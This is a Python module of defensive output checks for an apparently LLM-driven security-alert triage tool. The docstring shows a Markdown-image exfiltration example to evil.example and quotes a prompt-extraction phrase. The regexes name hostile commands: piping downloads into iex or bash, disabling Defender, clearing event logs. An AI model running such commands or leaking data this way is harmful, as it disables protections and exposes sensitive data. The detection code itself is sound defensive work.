"""Checks on what the model WROTE, independent of how it was manipulated.

The input guard (detector.py) tries to spot an injection before the model reads it. It
will miss some. These checks look at the effect an attacker wants instead, so they work
even when the attack itself went unnoticed (defence in depth):

  sanitize_markdown     model output is rendered as Markdown in the analyst's browser.
                        A Markdown image makes the BROWSER fetch a URL on its own, so
                        `![x](https://evil.example/?d=<alert data>)` leaks data with no
                        click (OWASP LLM05 / LLM02). Images are removed; links and bare
                        URLs to hosts outside the allowlist are defanged, as SOC reports
                        do with indicators: https://evil.example -> hxxps://evil[.]example
  dangerous_actions     response steps that disable security controls or download-and-
                        execute code ("disable the EDR", `iwr ... | iex`) are blocked;
                        steps that dismiss the alert ("mark as false positive") are flagged.
  leaks_system_prompt   8-word overlaps with the system prompt ("print your system prompt").
  severity_floor        the model may raise the SIEM rule's severity, never lower it.

All of this is deterministic: no model, testable without Ollama.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from urllib.parse import urlparse

SEVERITIES = ["low", "medium", "high", "critical"]

# ---- Markdown sanitizer --------------------------------------------------------------

_IMAGE = re.compile(r"!\[([^\]]*)\]\(([^)]*)\)")                    # ![alt](url "title")
_REF_DEF = re.compile(r"^[ \t]{0,3}\[[^\]]+\]:[ \t]*\S+.*$", re.MULTILINE)   # [id]: url
_LINK = re.compile(r"\[([^\]]*)\]\(\s*<?([^)\s>]*)>?[^)]*\)")         # [label](url)
_AUTOLINK = re.compile(r"<((?:https?|ftp)://[^>\s]+)>", re.IGNORECASE)
_BARE_URL = re.compile(r"\b(?:(?:https?|ftp)://|www\.)[^\s<>()\[\]\"'`]+", re.IGNORECASE)
_HTML_IMG = re.compile(r"<\s*img\b[^>]*>", re.IGNORECASE)
_PLACEHOLDER = "\x00{}\x00"


def _allowed(url: str, allowed_hosts: tuple[str, ...]) -> bool:
    parsed = urlparse(url if "://" in url else "https://" + url)
    host = (parsed.hostname or "").lower()
    return parsed.scheme in ("http", "https") and any(
        host == h or host.endswith("." + h) for h in allowed_hosts)


def defang(url: str) -> str:
    """https://evil.example/a -> hxxps://evil[.]example/a (not clickable, still readable)."""
    url = re.sub(r"^http", "hxxp", url, flags=re.IGNORECASE)
    url = re.sub(r"^ftp", "fxp", url, flags=re.IGNORECASE)
    rest = url.split("://", 1)
    host_and_path = rest[-1]
    host, sep, path = host_and_path.partition("/")
    host = host.replace(".", "[.]")
    return (rest[0] + "://" if len(rest) == 2 else "") + host + sep + path


@dataclass
class SanitizeReport:
    text: str
    removed_images: int = 0
    defanged_urls: list[str] = field(default_factory=list)

    @property
    def changed(self) -> bool:
        return bool(self.removed_images or self.defanged_urls)


def sanitize_markdown(text: str, allowed_hosts: list[str] | tuple[str, ...] = ()) -> SanitizeReport:
    allowed = tuple(h.lower() for h in allowed_hosts)
    report = SanitizeReport(text="")
    kept: list[str] = []

    def keep(s: str) -> str:
        kept.append(s)
        return _PLACEHOLDER.format(len(kept) - 1)

    def drop_image(m: re.Match) -> str:
        report.removed_images += 1
        return "[image removed]"

    def link(m: re.Match) -> str:
        label, url = m.group(1), m.group(2)
        if _allowed(url, allowed):
            return keep(m.group(0))
        if url:
            report.defanged_urls.append(url)
        shown = f" ({defang(url)})" if url.lower().startswith(("http", "ftp", "www.")) else ""
        return keep(label.replace("[", "(").replace("]", ")") + shown)

    def url(m: re.Match) -> str:
        u = m.group(1) if m.re is _AUTOLINK else m.group(0)
        if _allowed(u, allowed):
            return keep(m.group(0))
        report.defanged_urls.append(u)
        return keep(defang(u))

    t = _HTML_IMG.sub(drop_image, text)
    t = _IMAGE.sub(drop_image, t)
    t = _REF_DEF.sub("[link reference removed]", t)
    t = _LINK.sub(link, t)
    t = _AUTOLINK.sub(url, t)
    t = _BARE_URL.sub(url, t)
    t = t.replace("![", "!\\[")                  # anything image-like left is shown as text
    t = re.sub("\x00(\\d+)\x00", lambda m: kept[int(m.group(1))], t)
    report.text = t
    return report


# ---- Harmful or dismissive actions ---------------------------------------------------

_SECURITY_OBJECT = (r"(?:edr|xdr|antivirus|anti-virus|av|defender|firewall|logging|logs?|auditing|audit\s+policy|"
                    r"event\s+logs?|sysmon|amsi|tamper\s+protection|real-time\s+protection|security\s+"
                    r"(?:agent|tools?|software|monitoring|controls?)|monitoring|siem\s+(?:agent|forwarder))")
DANGEROUS = {
    "disables a security control": [
        re.compile(r"\b(?:disabl\w*|turn(?:ing)?\s+off|stop(?:ping)?|uninstall\w*|deactivat\w*|bypass\w*|"
                   r"kill(?:ing)?|clear(?:ing)?|delet\w*)\b(?:\W+[\w-]+){0,2}?\W+" + _SECURITY_OBJECT + r"\b",
                   re.IGNORECASE),
        re.compile(r"set-mppreference\s+[^\n]*-disable\w*", re.IGNORECASE),
        re.compile(r"add-mppreference\s+[^\n]*-exclusion\w*", re.IGNORECASE),
        re.compile(r"netsh\s+(?:adv)?firewall\s+[^\n]*\bstate\s+off\b", re.IGNORECASE),
        re.compile(r"\bwevtutil(?:\.exe)?\s+cl\b", re.IGNORECASE),
    ],
    "downloads and runs code": [
        re.compile(r"\b(?:iwr|irm|invoke-webrequest|invoke-restmethod|curl|wget|downloadstring)\b[^\n|]*\|\s*"
                   r"(?:iex|invoke-expression|bash|sh|zsh|python\d?|powershell|pwsh)\b", re.IGNORECASE),
        re.compile(r"\b(?:iex|invoke-expression)\s*\(", re.IGNORECASE),
        re.compile(r"\.downloadstring\s*\(", re.IGNORECASE),
        re.compile(r"\bmshta(?:\.exe)?\s+https?://", re.IGNORECASE),
    ],
}
DISMISSIVE = [
    re.compile(r"\b(?:mark|classify|close|treat|consider|label)\w*\b(?:\W+[\w-]+){0,4}?\W+(?:as\s+)?"
               r"(?:benign|false[\s-]positive|resolved|harmless|no\s+action)\b", re.IGNORECASE),
    re.compile(r"\bdo\s+not\s+escalate\b|\bno\s+(?:further\s+)?action\s+(?:is\s+)?(?:needed|required)\b",
               re.IGNORECASE),
]


_NEGATED = re.compile(r"\b(?:do\s+not|don't|never|avoid|without|must\s+not|should\s+not|attackers?\s+(?:may|often|can|will))\W+(?:\w+\W+)?$",
                      re.IGNORECASE)


def dangerous_actions(text: str) -> list[tuple[str, str]]:
    """(category, matched text) for every step that disables a control or runs fetched code.
    "Do not clear the event logs" and "attackers often disable Defender" are not advice to do it."""
    return [(cat, m.group(0)) for cat, pats in DANGEROUS.items() for p in pats for m in p.finditer(text)
            if not _NEGATED.search(text[max(0, m.start() - 40):m.start()])]


def dismissive(text: str) -> list[str]:
    return [m.group(0) for p in DISMISSIVE for m in p.finditer(text)]


# ---- System prompt leak --------------------------------------------------------------

_WORD = re.compile(r"[a-z0-9]+")


def _shingles(text: str, n: int) -> set[tuple[str, ...]]:
    w = _WORD.findall(text.lower())
    return {tuple(w[i:i + n]) for i in range(len(w) - n + 1)}


def leaks_system_prompt(output: str, prompts: list[str], allowed: list[str] = (), n: int = 8) -> bool:
    """True when `output` repeats n consecutive words of a prompt. Sentences the model is
    told to output (the refusal sentence) are passed in `allowed` and ignored."""
    secret = set().union(*(_shingles(p, n) for p in prompts)) - set().union(set(), *(_shingles(a, n) for a in allowed))
    return bool(secret & _shingles(output, n))


# ---- Severity ------------------------------------------------------------------------

def severity_floor(model: str, rule: str | None, escalate: bool = False) -> tuple[str, str]:
    """(final severity, explanation or ""). The SIEM rule's severity is a floor; with
    `escalate` (an injection was found in the alert) the floor moves up one level."""
    rank = {s: i for i, s in enumerate(SEVERITIES)}
    m = rank.get(str(model).lower(), 0)
    r = rank.get(str(rule).lower()) if rule else None
    notes = []
    final = m
    if r is not None and m < r:
        final = r
        notes.append(f"model said {SEVERITIES[m]}, below the SIEM rule's {SEVERITIES[r]}: kept {SEVERITIES[r]}")
    if escalate:
        up = min(max(final, r if r is not None else 0) + 1, len(SEVERITIES) - 1)
        if up > final:
            notes.append(f"raised to {SEVERITIES[up]} because the alert contains text aimed at the AI")
            final = up
    return SEVERITIES[final], "; ".join(notes)
